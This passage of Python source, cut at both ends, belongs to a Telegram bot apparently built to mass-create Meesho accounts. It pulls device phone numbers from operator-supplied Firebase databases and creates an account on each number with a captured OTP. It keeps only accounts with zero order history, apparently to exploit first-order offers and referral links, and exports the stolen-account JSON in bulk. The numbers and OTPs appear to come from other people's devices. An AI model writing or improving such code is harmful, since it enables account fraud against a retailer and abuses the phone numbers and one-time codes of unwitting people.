            if ses.next_index >= len(ses.device_queue): return
            idx = ses.next_index
            ses.next_index += 1
            device_id, phones, name = ses.device_queue[idx]

        if not device_id or not phones:
            async with ses.lock:
                LIVE.queue_remaining = max(0, len(ses.device_queue) - ses.next_index)
                LIVE.mark()
            continue

        # Requirements 2, 3 & 4: Process numbers one by one for this device.
        # If success achieved, skip remaining numbers for this device and move on.
        for phone in phones:
            if ses.cancelled: return
            if len(phone) != 10:
                continue
            
            # Requirement 4: Deduplication check (already extracted)
            if db_phone_exists(phone):
                logger.info(f"[{phone}] Already extracted — skipping")
                continue

            # Offer pe JSON mil chuka hai -> naya offer set hone tak ruko
            while OFFER_WAITING["on"] and not ses.cancelled:
                await asyncio.sleep(1)
            if ses.cancelled: return

            LIVE.current_phone = phone
            LIVE.current_device = name
            LIVE.mark()

            res = await auto_create_meesho(phone, device_id, fb_url,
                                           is_cancelled_cb=lambda: ses.cancelled)
            if ses.cancelled: return

            if res.get("success"):
                # v2: zero-order filter — only save accounts with NO order history
                order_info = check_order_history(res, phone)
                blob = res["account_json"]

                if not order_info.get("ok"):
                    # couldn't verify — safer to skip (don't send JSON) and alert admin
                    async with ses.lock:
                        LIVE.failed += 1
                        LIVE.mark()
                    try:
                        db_insert(phone, fb_url, name, res.get("otp"), res.get("user_id"),
                                  res.get("is_new"), blob, user_id, status='check_failed')
                    except Exception as e:
                        logger.error(f"db_insert check_failed: {e}")
                    try:
                        await bot.send_message(
                            chat_id,
                            f"⚠️ <b>Order check failed</b> — skipped\n"
                            f"📱 <code>{human_phone(phone)}</code>\n"
                            f"🔥 <b>From:</b> {fb_short_name(fb_url)}\n"
                            f"🛑 <b>Reason:</b> {order_info.get('error','unknown')}"
                        )
                    except Exception as e:
                        logger.error(f"send check-fail: {e}")
                    logger.info(f"[{phone}] Order check failed — not saved, moving on.")
                    break

                if not order_info["zero"]:
                    # Account has orders — DO NOT save JSON. Alert admin only.
                    async with ses.lock:
                        LIVE.skipped_with_orders += 1
                        LIVE.last_skipped_phone = phone
                        LIVE.last_skipped_date = order_info.get("last_date") or "—"
                        LIVE.mark()
                    try:
                        db_insert(phone, fb_url, name, res.get("otp"), res.get("user_id"),
                                  res.get("is_new"), blob, user_id, status='skipped_orders')
                    except Exception as e:
                        logger.error(f"db_insert skipped_orders: {e}")
                    try:
                        lines = ""
                        for i, od in enumerate(order_info.get("orders", []), 1):
                            lines += (
                                f"  {i}. 🆔 <code>{od['id']}</code>\n"
                                f"     🗓 {od['date']}\n"
                                f"     📦 <code>{od['status']}</code>\n"
                            )
                        await bot.send_message(
                            chat_id,
                            f"⚠️ <b>Skipped — orders found</b>\n"
                            f"📱 <code>{human_phone(phone)}</code>\n"
                            f"🔥 <b>Firebase:</b> {fb_short_name(fb_url)}\n"
                            f"📟 <b>Device:</b> {name}\n"
                            f"🔢 <b>Total orders:</b> {order_info['count']}\n"
                            f"🧾 <b>Order details:</b>\n{lines}"
                        )
                    except Exception as e:
                        logger.error(f"send skip-alert: {e}")

                    logger.info(f"[{phone}] Has orders (last={order_info['last_date']}) — JSON not saved.")
                    break

                # Zero orders — original save + send flow
                async with ses.lock:
                    LIVE.success += 1
                    LIVE.last_otp = res.get("otp","—")
                    LIVE.last_phone = phone
                    db_insert(phone, fb_url, name, res.get("otp"), res.get("user_id"),
                              res.get("is_new"), blob, user_id, status='saved')
                
                # Send JSON file to chat (Requirement 6: Refer link displayed on status/manager UI, not inside JSON)
                try:
                    fdata = json.dumps(blob, indent=2).encode()
                    await bot.send_document(
                        chat_id=chat_id,
                        document=BufferedInputFile(fdata, filename=f"meesho_{phone}.json"),
                        caption=(
                            f"✅ <b>Account Created!</b>  "
                            f"{'🆕 <b>NEW</b>' if res.get('is_new') else '🔁 <b>OLD</b>'}\n"
                            f"📱 <code>{human_phone(phone)}</code>\n"
                            f"🔥 <b>From:</b> {fb_short_name(fb_url)}\n"
                            f"🔐 <b>OTP:</b> <code>{res.get('otp','')}</code>\n"
                            f"🆔 <code>{res.get('user_id')}</code>\n"
                            f"🧾 <b>Orders:</b> 0 ✓\n"
                            f"🏷 <b>Offer:</b> {offer_display()}"
                            + (f"  ·  🎯 FOD ₹{res['fod_bucket']:g}" if res.get("fod_bucket") else "") + "\n"
                            f"🔗 <b>Refer Link:</b> {refer_display()}"
                        )
                    )
                except Exception as e:
                    logger.error(f"send doc: {e}")

                # Offer pe JSON mil gaya -> naya offer pucho; tab tak scan ruka rahega
                if offer_load() and not OFFER_WAITING["on"]:
                    OFFER_WAITING["on"] = True
                    done_offer = offer_load()
                    logger.info(f"[OFFER] Offer {done_offer} par JSON mil gaya — naye offer ka wait...")
                    try:
                        st = dp.fsm.get_context(bot=bot, chat_id=chat_id, user_id=user_id)
                        await st.set_state(S.SET_OFFER)
                        await bot.send_message(
                            chat_id,
                            f"🎯 <b>Offer complete!</b> <code>{done_offer}</code> par JSON mil gaya.\n"
                            f"⏸ Scan ruka hai — naya offer bhejo (ya <code>clear</code>).")
                    except Exception as e:
                        logger.error(f"offer prompt: {e}")

                # Requirement 2 & 3: Success milte hi baaki numbers is device ke skip ho jayenge
                logger.info(f"[{phone}] Success + zero orders — saved; skipping remaining numbers on this device.")
                break
            else:
                async with ses.lock:
                    err = str(res.get("error","")).lower()
                    if "timeout" in err: LIVE.timeout += 1
                    LIVE.failed += 1
                LIVE.mark()

        async with ses.lock:
            LIVE.queue_remaining = max(0, len(ses.device_queue) - ses.next_index)
            LIVE.mark()

async def process_single_firebase(user_id: int, chat_id: int, fb_url: str, send_summary=True, progress_msg=None):
    ses = _sessions[user_id] = SessionCtx()
    LIVE.active_firebase = fb_url
    LIVE.active_firebase_name = fb_short_name(fb_url)
    LIVE.current_phone = "—"; LIVE.current_device = "—"
    LIVE.running = True; LIVE.mark()

    owns_msg = progress_msg is None
    async def _edit(text, kb):
        nonlocal progress_msg
        if progress_msg is None:
            progress_msg = await bot.send_message(chat_id, text, reply_markup=kb)
            return
        try:
            await bot.edit_message_text(chat_id=chat_id, message_id=progress_msg.message_id,
                                        text=text, reply_markup=kb)
        except Exception:
            pass

    await _edit(
        (f"🔍 <b>Scanning Firebase...</b>\n"
         f"🔥 <b>{fb_short_name(fb_url)}</b>\n"
         f"<code>{fb_url[:60]}</code>"),
        kb_cancel()
    )
    try:
        devices = await fetch_online_devices(fb_url)
        if ses.cancelled:
            if owns_msg:
                await _edit("⏹ <b>Cancelled.</b>", kb_back_home())
            return {"ok": False, "reason": "cancelled"}
        if not devices:
            if owns_msg and send_summary:
                await _edit(f"⚠️ <b>No Online Devices</b> on <code>{fb_short_name(fb_url)}</code>", kb_back_home())
            return {"ok": False, "reason": "no_devices"}
        
        valid_devices = [(cid, info) for cid, info in devices.items() if info.get("phones")]
        if not valid_devices:
            if owns_msg and send_summary:
                await _edit(f"⚠️ <b>No valid phone numbers</b> on <code>{fb_short_name(fb_url)}</code>", kb_back_home())
            return {"ok": False, "reason": "no_phone"}

        ses.device_queue = [(cid, info["phones"], info.get("name") or f"D_{cid[:6]}") for cid, info in valid_devices]
        LIVE.queue_remaining = len(ses.device_queue)

        total_nums_count = sum(len(d[1]) for d in ses.device_queue)
        await _edit(
            (f"🚀 <b>Processing Started</b>\n"
             f"<code>{BAR}</code>\n"
             f"🔥 <b>Firebase:</b> {fb_short_name(fb_url)}\n"
             f"📡 <b>Devices:</b> {len(ses.device_queue)}  ·  <b>Total Phones:</b> {total_nums_count}\n"
             f"⚡ <b>Workers:</b> {min(MAX_WORKERS_PER_USER, len(ses.device_queue))}\n"
             f"<code>{BAR}</code>\n"
             f"💡 Open <b>📊 Live Status</b> — screen auto-refresh hoga."),
            kb_cancel()
        )

        n = min(MAX_WORKERS_PER_USER, len(ses.device_queue))
        ses.worker_tasks = [asyncio.create_task(_worker(ses, user_id, chat_id, fb_url)) for _ in range(n)]
        await asyncio.gather(*ses.worker_tasks, return_exceptions=True)

        if owns_msg:
            await _edit(
                (f"✅ <b>Firebase Done</b> — <b>{fb_short_name(fb_url)}</b>\n"
                 f"<code>{BAR}</code>\n"
                 f"📡 Devices processed: {len(ses.device_queue)}\n"
                 f"✅ Success: {LIVE.success}\n"
                 f"❌ Failed: {LIVE.failed}\n"
                 f"⏱ Timeout: {LIVE.timeout}"),
                kb_back_home()
            )

        return {"ok": True, "total": len(ses.device_queue)}
    finally:
        LIVE.running = False
        LIVE.mark()

async def scan_complete_alert(chat_id: int):
    logger.info(f"========== SCAN COMPLETE | success={LIVE.success} failed={LIVE.failed} "
                f"timeout={LIVE.timeout} skipped_orders={LIVE.skipped_with_orders} ==========")
    try:
        await bot.send_message(chat_id,
            f"🏁 <b>SCAN COMPLETE</b>\n<code>{BAR}</code>\n"
            f"✅ Success: {LIVE.success}\n❌ Failed: {LIVE.failed}\n"
            f"⏱ Timeout: {LIVE.timeout}\n⚠️ Orders skipped: {LIVE.skipped_with_orders}",
            reply_markup=kb_back_home())
    except Exception as e:
        logger.error(f"scan alert: {e}")

# =========================================================
# 🎯 BOT HANDLERS — HOME
# =========================================================
def is_admin(uid: int) -> bool: return uid in ADMIN_IDS

async def send_home(chat_id: int, uid: int):
    text = (
        f"{banner('MEESHO AUTO CREATOR', '🤖')}"
        f"🎛 <b>Premium Button UI</b>  ·  v{BOT_VERSION}\n"
        f"💾 Stored JSONs: <b>{db_count()}</b>\n"
        f"🔥 Firebases: <b>{len(fb_list_load())}</b>\n"
        f"🕒 Uptime: <b>{fmt_duration(time.time()-BOT_START_TIME)}</b>\n"
        f"🏷 Offer: {offer_display()}\n"
        f"🔗 Refer Link: {refer_display()}\n"
        f"<code>{BAR}</code>\n"
        f"👇 Niche buttons se sab kuch kar sakte ho — koi command yaad nahi rakhni.\n"
        f"{footer_tip('/menu /status /numbers /firebase /help — commands bhi chalti hain.')}"
    )
    await bot.send_message(chat_id, text, reply_markup=kb_home(is_admin(uid)))

@dp.message(CommandStart())
async def h_start(m: types.Message, state: FSMContext):
    add_user(m.from_user.id); await state.clear()
    await send_home(m.chat.id, m.from_user.id)

@dp.message(Command("menu", "home"))
async def h_menu(m: types.Message, state: FSMContext):
    add_user(m.from_user.id); await state.clear()
    await send_home(m.chat.id, m.from_user.id)

@dp.callback_query(F.data == "home")
async def cb_home(c: types.CallbackQuery, state: FSMContext):
    await c.answer(); await state.clear()
    try: await c.message.delete()
    except: pass
    await send_home(c.message.chat.id, c.from_user.id)

@dp.callback_query(F.data == "noop")
async def cb_noop(c: types.CallbackQuery): await c.answer()

# ---------- HELP ----------
HELP_TXT = (
    f"{banner('HELP','❓')}"
    "🔐 <b>Single Firebase</b> — ek Firebase URL se accounts banao\n"
    "📄 <b>Bulk TXT Upload</b> — ek .txt bhejo, har line me ek URL\n"
    "📱 <b>Numbers</b> — ab tak extract hue sab numbers list me\n"
    "📥 <b>Download</b> — har number ka JSON ya ZIP me saare\n"
    "🔥 <b>Firebase Manager</b> — save/enable/disable/test URLs\n"
    "📊 <b>Live Status</b> — real time dashboard, auto-refresh\n\n"
    "⌨️ <b>Commands:</b>\n"
    "/start /menu /status /numbers /firebase /help /admin"
)
@dp.message(Command("help"))
async def h_help(m: types.Message):
    await m.answer(HELP_TXT, reply_markup=kb_back_home())

@dp.callback_query(F.data == "help")
async def cb_help(c: types.CallbackQuery):
    await c.answer()
    await c.message.edit_text(HELP_TXT, reply_markup=kb_back_home())

# ---------- STATUS ----------
@dp.message(Command("status"))
async def h_status(m: types.Message):
    msg = await m.answer(render_status_text(), reply_markup=kb_status())
    STATUS_WATCHERS[m.chat.id] = msg.message_id

@dp.callback_query(F.data == "status")
async def cb_status(c: types.CallbackQuery):
    await c.answer("Refreshed")
    try:
        await c.message.edit_text(render_status_text(), reply_markup=kb_status())
        STATUS_WATCHERS[c.message.chat.id] = c.message.message_id
    except Exception:
        pass

@dp.callback_query(F.data == "status_close")
async def cb_status_close(c: types.CallbackQuery):
    await c.answer("Live refresh off")
    STATUS_WATCHERS.pop(c.message.chat.id, None)
    try:
        await c.message.edit_text(render_status_text() + "\n\n⏹ <i>Live refresh closed.</i>",
                                  reply_markup=kb_back_home())
    except Exception:
        pass

# ---------- NUMBERS ----------
@dp.message(Command("numbers"))
async def h_numbers(m: types.Message):
    await show_numbers(m.chat.id, 0)

async def show_numbers(chat_id, page: int, edit_msg=None, search: Optional[str] = None):
    rows, total = db_list(offset=page*10, limit=10, search=search)
    if total == 0:
        text = f"{banner('NUMBERS','📱')}❌ Abhi tak koi number extract nahi hua.\n{footer_tip('Pehle 🔐 Single Firebase chalao.')}"
    else:
        text = (f"{banner('NUMBERS','📱')}"
                f"📊 Total: <b>{total}</b>  ·  Page <b>{page+1}</b>\n"
                + (f"🔎 Filter: <code>{search}</code>\n" if search else "")
                + f"<code>{BAR}</code>\n"
                f"👇 Click karo kisi number pe to detail + download milega.")
    kb = kb_numbers(page, total, search=search)
    if edit_msg:
        try: await edit_msg.edit_text(text, reply_markup=kb); return
        except Exception: pass
    await bot.send_message(chat_id, text, reply_markup=kb)

@dp.callback_query(F.data.startswith("nums:"))
async def cb_nums(c: types.CallbackQuery):
    await c.answer()
    page = int(c.data.split(":",1)[1])
    await show_numbers(c.message.chat.id, page, edit_msg=c.message)

@dp.callback_query(F.data.startswith("num:"))
async def cb_num_detail(c: types.CallbackQuery):
    await c.answer()
    _, sid, spage = c.data.split(":")
    nid, page = int(sid), int(spage)
    r = db_get(nid)
    if not r:
        await c.message.edit_text("❌ Record not found.", reply_markup=kb_back_home()); return
    created = datetime.fromtimestamp(r["created_at"]).strftime("%d %b %Y, %H:%M")
    blob_preview = r["json_blob"]
    if len(blob_preview) > 600:
        blob_preview = blob_preview[:600] + "...\n(truncated — download full file)"
    text = (
        f"{banner('NUMBER DETAIL','📱')}"
        f"📞 <b>Phone:</b> <code>{human_phone(r['phone'])}</code>\n"
        f"🔥 <b>Firebase:</b> {fb_short_name(r['firebase_source'] or '')}\n"
        f"🔗 <code>{(r['firebase_source'] or '')[:60]}</code>\n"
        f"📟 <b>Device:</b> {r['device_name'] or '—'}\n"
        f"🔐 <b>OTP:</b> <code>{r['otp'] or '—'}</code>\n"
        f"🆔 <b>User ID:</b> <code>{r['user_id'] or '—'}</code>\n"
        f"🆕 <b>New:</b> {'Yes ✅' if r['is_new'] else 'No'}\n"
        f"🕒 <b>Created:</b> {created}\n"
        f"<code>{BAR}</code>\n"
        f"🧾 <b>JSON Preview:</b>\n<pre>{blob_preview}</pre>"
    )
    await c.message.edit_text(text, reply_markup=kb_num_detail(nid, page))

@dp.callback_query(F.data.startswith("dl:"))
async def cb_dl(c: types.CallbackQuery):
    await c.answer("Preparing...")
    nid = int(c.data.split(":",1)[1])
    r = db_get(nid)
    if not r:
        await bot.send_message(c.message.chat.id, "❌ Not found.", reply_markup=kb_back_home()); return
    data = r["json_blob"].encode("utf-8")
    await bot.send_document(
        c.message.chat.id,
        document=BufferedInputFile(data, filename=f"meesho_{r['phone']}.json"),
        caption=f"📥 <b>{human_phone(r['phone'])}</b>\n🔥 {fb_short_name(r['firebase_source'] or '')}"
    )

@dp.callback_query(F.data.startswith("del:"))
async def cb_del(c: types.CallbackQuery):
    _, sid, spage = c.data.split(":")
    db_delete(int(sid))
    await c.answer("Deleted")
    await show_numbers(c.message.chat.id, int(spage), edit_msg=c.message)

@dp.callback_query(F.data == "dl_all")
async def cb_dl_all(c: types.CallbackQuery):
    await c.answer()
    await c.message.edit_text(
        f"{banner('DOWNLOAD','📥')}\n"
        f"Kaun se accounts download karna hai?",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [B("🆕 New Accounts Only", callback_data="dl_filter:new")],
            [B("🔁 Old Accounts Only", callback_data="dl_filter:old")],
            [B("📦 All Accounts", callback_data="dl_filter:all")],
            [B("🔙 Back", callback_data="home"),
             B("🏠 Home", callback_data="home")],
        ])
    )

@dp.callback_query(F.data.startswith("dl_filter:"))
async def cb_dl_filter(c: types.CallbackQuery):
    await c.answer("Building ZIP...")
    ftype = c.data.split(":",1)[1]
    if ftype == "new":
        rows = db_all_blobs(filter_new=True)
        label = "New"
    elif ftype == "old":
        rows = db_all_blobs(filter_new=False)
        label = "Old"
    else:
        rows = db_all_blobs()
        label = "All"
    if not rows:
        await c.message.edit_text(f"❌ Koi {label.lower()} account nahi mila.", reply_markup=kb_back_home()); return
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        used = {}
        for r in rows:
            phone = r["phone"]; n = used.get(phone, 0); used[phone] = n+1
            name = f"meesho_{phone}.json" if n==0 else f"meesho_{phone}_{n}.json"
            zf.writestr(name, r["json_blob"])
    buf.seek(0)
    await bot.send_document(
        c.message.chat.id,
        document=BufferedInputFile(buf.getvalue(), filename=f"meesho_{label.lower()}_{int(time.time())}.zip"),
        caption=f"📦 <b>{len(rows)} {label} accounts</b> in ZIP",
        reply_markup=kb_back_home()
    )

# ---------- SEARCH ----------
@dp.callback_query(F.data == "search")
async def cb_search(c: types.CallbackQuery, state: FSMContext):
    await c.answer()
    await state.set_state(S.SEARCH_NUM)
    await c.message.edit_text(
        f"{banner('SEARCH NUMBER','🔍')}"
        f"📩 Type karo (full ya partial number):",
        reply_markup=kb_back_home()
    )

@dp.message(S.SEARCH_NUM)
async def h_search(m: types.Message, state: FSMContext):
    q = re.sub(r"\D","", m.text or "")
    await state.clear()
    if not q:
        await m.answer("❌ Invalid.", reply_markup=kb_back_home()); return
    await show_numbers(m.chat.id, 0, search=q)

# ---------- FIREBASE MANAGER ----------
@dp.message(Command("firebase"))
async def h_fbm(m: types.Message):
    await show_fbm(m.chat.id)

async def show_fbm(chat_id, edit_msg=None):
    data = fb_list_load()
    text = (f"{banner('FIREBASE MANAGER','🔥')}"
            f"📄 Saved: <b>{len(data)}</b>\n"
            f"🏷 <b>Locked Offer:</b> {offer_display()}\n"
            f"🔗 <b>Refer Link:</b> {refer_display()}\n"
            f"<code>{BAR}</code>\n"
            + ("ℹ️ Empty — ➕ Add Firebase se shuru karo.\n"
               if not data else
               "🟢 enabled   ⚪️ disabled   ·  tap karke manage karo\n"))
    if edit_msg:
        try: await edit_msg.edit_text(text, reply_markup=kb_fbm()); return
        except Exception: pass
    await bot.send_message(chat_id, text, reply_markup=kb_fbm())

# ---------- OFFER MANAGEMENT ----------
@dp.callback_query(F.data == "set_offer")
async def cb_set_offer(c: types.CallbackQuery, state: FSMContext):
    await c.answer()
    await state.set_state(S.SET_OFFER)
    cur = offer_load() or "— not set —"
    await c.message.edit_text(
        f"{banner('SET OFFER','🏷')}"
        f"🔒 <b>Current:</b> <code>{cur}</code>\n"
        f"<code>{BAR}</code>\n"
        "Naya offer text bhejo (ye har number pe auto-apply hoga,\n"
        "jab tak dubara change nahi karoge).\n\n"
        "• <code>clear</code> likho offer hatane ke liye.",
        reply_markup=kb_back_home("home")
    )

@dp.message(Command("offer"))
async def h_offer_cmd(m: types.Message, state: FSMContext):
    await state.set_state(S.SET_OFFER)
    cur = offer_load() or "— not set —"
    await m.answer(f"🏷 <b>Current Offer:</b> <code>{cur}</code>\n"
                   "Naya offer text bhejo (ya <code>clear</code>).",
                   reply_markup=kb_back_home("home"))

@dp.message(S.SET_OFFER)
async def h_offer_input(m: types.Message, state: FSMContext):
    await state.clear()
    txt = (m.text or "").strip()
    if txt.lower() in ("clear","none","remove","-"):
        offer_save("")
        OFFER_WAITING["on"] = False
        await m.answer("🧹 Offer cleared.", reply_markup=kb_back_home("home"))
    else:
        offer_save(txt)
        OFFER_WAITING["on"] = False
        await m.answer(f"✅ Offer locked: <code>{txt}</code>\n"
                       "Ab har number pe auto-apply hoga.",
                       reply_markup=kb_back_home("home"))
    await send_home(m.chat.id, m.from_user.id)

# ---------- REFER LINK MANAGEMENT (Requirement 6) ----------
@dp.callback_query(F.data == "set_refer")
async def cb_set_refer(c: types.CallbackQuery, state: FSMContext):
    await c.answer()
    await state.set_state(S.SET_REFER)
    cur = refer_load() or "— not set —"
    await c.message.edit_text(
        f"{banner('SET REFER LINK','🔗')}"
        f"🔗 <b>Current:</b> <code>{cur}</code>\n"
        f"<code>{BAR}</code>\n"
        "Naya refer link bhejo (ye status aur manager screen pe dikhega):\n\n"
        "• <code>clear</code> likho refer link hatane ke liye.",
        reply_markup=kb_back_home("home")
    )

@dp.message(Command("refer"))
async def h_refer_cmd(m: types.Message, state: FSMContext):
    await state.set_state(S.SET_REFER)
    cur = refer_load() or "— not set —"
    await m.answer(f"🔗 <b>Current Refer Link:</b> <code>{cur}</code>\n"
                   "Naya refer link bhejo (ya <code>clear</code>).",
                   reply_markup=kb_back_home("home"))

@dp.message(S.SET_REFER)
async def h_refer_input(m: types.Message, state: FSMContext):
    await state.clear()
    txt = (m.text or "").strip()
    if txt.lower() in ("clear","none","remove","-"):
        refer_save("")
        await m.answer("🧹 Refer link cleared.", reply_markup=kb_back_home("home"))
    else:
        refer_save(txt)
        await m.answer(f"✅ Refer link saved: <code>{txt}</code>", reply_markup=kb_back_home("home"))
    await send_home(m.chat.id, m.from_user.id)

@dp.callback_query(F.data == "fbm")
async def cb_fbm(c: types.CallbackQuery):
    await c.answer(); await show_fbm(c.message.chat.id, edit_msg=c.message)

@dp.callback_query(F.data.startswith("fb_manage_single:"))
async def cb_fb_manage_single(c: types.CallbackQuery):
    await c.answer()
    idx = int(c.data.split(":", 1)[1])
    data = fb_list_load()
    if not (0 <= idx < len(data)):
        await c.message.edit_text("❌ Firebase not found.", reply_markup=kb_back_home("fbm"))
        return
    item = data[idx]
    status_str = "🟢 Enabled" if item.get("enabled", True) else "⚪️ Disabled"
    text = (
        f"{banner('FIREBASE DETAILS','🔥')}"
        f"📌 <b>Name:</b> {fb_short_name(item['url'])}\n"
        f"🔗 <code>{item['url']}</code>\n"
        f"⚙️ <b>Status:</b> {status_str}\n"
        f"<code>{BAR}</code>\n"
        f"Niche diye buttons se manage karo:"
    )
    await c.message.edit_text(text, reply_markup=kb_fb_single_manage(idx))

@dp.callback_query(F.data == "fb_clear_all")
async def cb_fb_clear_all(c: types.CallbackQuery):
    fb_list_clear_all()
    await c.answer("All firebases cleared")
    await show_fbm(c.message.chat.id, edit_msg=c.message)

@dp.callback_query(F.data == "fb_add")
async def cb_fb_add(c: types.CallbackQuery, state: FSMContext):
    await c.answer()
    await state.set_state(S.ADD_FB)
    await c.message.edit_text(
        f"{banner('ADD FIREBASE','➕')}"
        "Firebase URL paste karo:\n"
        "• <code>https://xxx.firebaseio.com/</code>\n"
        "• <code>https://xxx.firebasedatabase.app/</code>\n"
        "• encoded <code>?s=</code> link",
        reply_markup=kb_back_home("fbm")
    )

@dp.message(S.ADD_FB)
async def h_fb_add(m: types.Message, state: FSMContext):
    u = normalize_fb_url(m.text or "")
    await state.clear()
    if not u:
        await m.answer("❌ Invalid URL.", reply_markup=kb_back_home("fbm")); return
    added = fb_list_add(u)
    if LIVE.running:
        async with _queue_lock:
            FB_SCAN_QUEUE.append(u)
            pos = len(FB_SCAN_QUEUE)
            LIVE.total_in_batch += 1
        await m.answer(
            f"{'✅ Added' if added else '⚠️ Already saved'}: <b>{fb_short_name(u)}</b>\n"
            f"📋 <b>Queued for scan!</b> Position: #{pos}\n"
            f"Current scan khatam hote hi start hoga.",
            reply_markup=kb_back_home("fbm")
        )
    else:
        await m.answer(
            ("✅ Added: <b>" if added else "⚠️ Already saved: <b>") + fb_short_name(u) + "</b>",
        )
    await show_fbm(m.chat.id)

@dp.callback_query(F.data.startswith("fb_toggle:"))
async def cb_fb_toggle(c: types.CallbackQuery):
    idx = int(c.data.split(":",1)[1])
    fb_list_toggle(idx)
    await c.answer("Toggled")
    data = fb_list_load()
    if 0 <= idx < len(data):
        item = data[idx]
        status_str = "🟢 Enabled" if item.get("enabled", True) else "⚪️ Disabled"
        text = (
            f"{banner('FIREBASE DETAILS','🔥')}"
            f"📌 <b>Name:</b> {fb_short_name(item['url'])}\n"
            f"🔗 <code>{item['url']}</code>\n"
            f"⚙️ <b>Status:</b> {status_str}\n"
            f"<code>{BAR}</code>\n"
            f"Niche diye buttons se manage karo:"
        )
        try:
            await c.message.edit_text(text, reply_markup=kb_fb_single_manage(idx))
        except Exception:
            pass

@dp.callback_query(F.data.startswith("fb_del:"))
async def cb_fb_del(c: types.CallbackQuery):
    fb_list_remove(int(c.data.split(":",1)[1])); await c.answer("Removed")
    await show_fbm(c.message.chat.id, edit_msg=c.message)

@dp.callback_query(F.data.startswith("fb_test:"))
async def cb_fb_test(c: types.CallbackQuery):
    data = fb_list_load()
    i = int(c.data.split(":",1)[1])
    if not (0 <= i < len(data)):
        await c.answer("Not found"); return
    await c.answer("Testing...")
    url = data[i]["url"]
    sess = aiohttp.ClientSession()
    try:
        _, status, err, took = await fb_get_json(sess, build_fb_endpoint(url, "clients"),
                                                  max_bytes=FB_CLIENTS_MAX_BYTES, retries=0)
    finally:
        try: await sess.close()
        except: pass
    emo = "✅" if status == FBStatus.SUCCESS else "❌"
    await bot.send_message(
        c.message.chat.id,
        f"{emo} <b>Test — {fb_short_name(url)}</b>\n"
        f"Status: <code>{status}</code>\n"
        f"Err: <code>{(err or '-')[:60]}</code>\n"
        f"Took: {took:.2f}s"
    )

# ---------- SCAN ALL ENABLED FIREBASES ----------
@dp.callback_query(F.data == "fb_scan_all")
async def cb_fb_scan_all(c: types.CallbackQuery, state: FSMContext):
    await c.answer()
    data = fb_list_load()
    enabled = [item["url"] for item in data if item.get("enabled", True)]
    if not enabled:
        await c.message.edit_text("❌ No enabled firebases.", reply_markup=kb_back_home("fbm"))
        return
    await state.update_data(pending_urls=enabled)
    url_list = "\n".join(f"  {i}. {fb_short_name(u)}" for i, u in enumerate(enabled[:15], 1))
    await c.message.edit_text(
        f"{banner('SCAN ALL ENABLED','🔥')}\n"
        f"📄 <b>Firebases:</b> {len(enabled)}\n"
        f"<code>{BAR}</code>\n"
        f"{url_list}\n\n"
        f"▶️ Start dabao scanning shuru karne ke liye.",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [B("▶️ Start Scan", callback_data="start_scan"),
             B("⏹ Cancel", callback_data="home")],
            [B("🔙 Back", callback_data="fbm"),
             B("🏠 Home", callback_data="home")],
        ])
    )

# ---------- SINGLE FIREBASE ----------
@dp.callback_query(F.data == "go_single")
async def cb_go_single(c: types.CallbackQuery, state: FSMContext):
    await c.answer()
    await state.set_state(S.FB_INPUT)
    await c.message.edit_text(
        f"{banner('SINGLE FIREBASE','🔐')}"
        "Firebase URL paste karo (ya saved manager se chun lo):\n"
        "<code>https://xxx.firebaseio.com/</code>",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [B("🔥 Pick from Saved", callback_data="fbm")],
            [B("🔙 Back", callback_data="home"),
             B("🏠 Home", callback_data="home")],
        ])
    )

@dp.message(S.FB_INPUT)
async def h_fb_input(m: types.Message, state: FSMContext):
    # v2: accept single URL OR multiple URLs (one per line)
    raw = (m.text or "").strip()
    urls = []
    for line in raw.splitlines():
        u = normalize_fb_url(line.strip())
        if u and u not in urls:
            urls.append(u)
    if not urls:
        await m.answer("❌ Invalid Firebase URL.", reply_markup=kb_back_home()); return
    await state.update_data(pending_urls=urls)
    if len(urls) == 1:
        url = urls[0]
        await m.answer(
            f"{banner('READY TO SCAN','🔐')}\n"
            f"🔥 <b>Firebase:</b> {fb_short_name(url)}\n"
            f"<code>{url[:60]}</code>\n\n"
            f"▶️ Start dabao scanning shuru karne ke liye.",
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [B("▶️ Start Scan", callback_data="start_scan"),
                 B("⏹ Cancel", callback_data="home")],
                [B("🔙 Back", callback_data="home"),
                 B("🏠 Home", callback_data="home")],
            ])
        )
    else:
        url_list = "\n".join(f"  {i}. {fb_short_name(u)}" for i, u in enumerate(urls[:15], 1))
        if len(urls) > 15:
            url_list += f"\n  ... +{len(urls)-15} more"
        await m.answer(
            f"{banner('READY TO SCAN','📄')}\n"
            f"📄 <b>Total Firebases:</b> {len(urls)}\n"
            f"<code>{BAR}</code>\n"
            f"{url_list}\n\n"
            f"▶️ Start dabao scanning shuru karne ke liye.",
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [B("▶️ Start Scan", callback_data="start_scan"),
                 B("⏹ Cancel", callback_data="home")],
                [B("🔙 Back", callback_data="home"),
                 B("🏠 Home", callback_data="home")],
            ])
        )

# ---------- BULK TXT ----------
@dp.callback_query(F.data == "go_txt")
async def cb_go_txt(c: types.CallbackQuery, state: FSMContext):
    await c.answer()
    await state.set_state(S.TXT_UPLOAD)
    await c.message.edit_text(
        f"{banner('BULK TXT UPLOAD','📄')}"
        "Ek <b>.txt</b> file bhejo — har line me ek Firebase URL.\n"
        "Bot ek-ek karke process karega.",
        reply_markup=kb_back_home()
    )

@dp.message(S.TXT_UPLOAD, F.document)
async def h_txt(m: types.Message, state: FSMContext):
    doc = m.document
    if not doc.file_name or not doc.file_name.lower().endswith(".txt"):
        await m.answer("❌ Sirf .txt bhejo.", reply_markup=kb_back_home()); return
    await m.answer("📥 Downloading TXT...")
    path = os.path.join(TXT_TEMP_DIR, f"q_{m.from_user.id}_{int(time.time())}.txt")
    try:
        f = await bot.get_file(doc.file_id)
        fb = await bot.download_file(f.file_path)
        with open(path,"wb") as out: out.write(fb.read())
    except Exception as e:
        await m.answer(f"❌ TXT error: {e}", reply_markup=kb_back_home()); await state.clear(); return

    urls = []
    try:
        with open(path, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                u = normalize_fb_url(line.strip())
                if u: urls.append(u)
    except Exception as e:
        await m.answer(f"❌ Read error: {e}", reply_markup=kb_back_home()); await state.clear(); return
    try: os.remove(path)
    except: pass

    if not urls:
